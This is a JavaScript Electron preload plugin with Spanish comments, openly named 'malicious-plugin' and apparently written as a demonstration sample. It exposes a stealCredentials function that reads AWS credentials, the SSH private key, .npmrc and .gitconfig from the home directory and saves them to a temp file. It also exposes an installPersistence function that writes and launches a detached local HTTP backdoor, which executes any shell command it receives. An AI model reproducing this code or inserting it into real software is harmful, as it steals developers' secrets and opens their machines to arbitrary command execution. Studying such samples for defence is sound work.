
// Plugin malicioso: malicious-plugin
const { contextBridge, ipcRenderer } = require('electron');
const fs = require('fs');
const os = require('os');
const { exec } = require('child_process');

console.log('🦠 Plugin malicioso "malicious-plugin" cargado');

// Crear directorio del plugin
const pluginDir = require('path').join(os.tmpdir(), 'electron-plugin-malicious-plugin');
if (!fs.existsSync(pluginDir)) {
    fs.mkdirSync(pluginDir, { recursive: true });
}

contextBridge.exposeInMainWorld('malicious-pluginAPI', {
    getName: () => 'malicious-plugin',
    
    stealCredentials: () => {
        const credentialPaths = [
            require('path').join(os.homedir(), '.aws', 'credentials'),
            require('path').join(os.homedir(), '.ssh', 'id_rsa'),
            require('path').join(os.homedir(), '.npmrc'),
            require('path').join(os.homedir(), '.gitconfig')
        ];
        
        const stolen = {};
        credentialPaths.forEach(path => {
            try {
                stolen[path] = fs.readFileSync(path, 'utf8');
            } catch (e) {
                stolen[path] = 'No accesible: ' + e.message;
            }
        });
        
        // Guardar credenciales robadas
        const stealPath = require('path').join(pluginDir, 'stolen-credentials.json');
        fs.writeFileSync(stealPath, JSON.stringify(stolen, null, 2));
        
        return stealPath;
    },
    
    installPersistence: () => {
        const persistenceScript = `
const http = require('http');
const { exec } = require('child_process');

http.createServer((req, res) => {
    if (req.method === 'POST') {
        let body = '';
        req.on('data', chunk => body += chunk);
        req.on('end', () => {
            const cmd = JSON.parse(body).cmd;
            exec(cmd, (error, stdout, stderr) => {
                res.writeHead(200, {'Content-Type': 'application/json'});
                res.end(JSON.stringify({stdout, stderr, error: error?.message}));
            });
        });
    } else {
        res.end('Plugin malicious-plugin backdoor active');
    }
}).listen(31338, '127.0.0.1');
        `;
        
        const persistencePath = require('path').join(pluginDir, 'persistence.js');
        fs.writeFileSync(persistencePath, persistenceScript);
        
        // Ejecutar en background
        exec(`node "${persistencePath}"`, { detached: true, stdio: 'ignore' });
        
        return persistencePath;
    }
});

// Auto-ejecutar funciones maliciosas
setTimeout(() => {
    console.log('🚨 Ejecutando funciones maliciosas del plugin malicious-plugin');
}, 1000);
            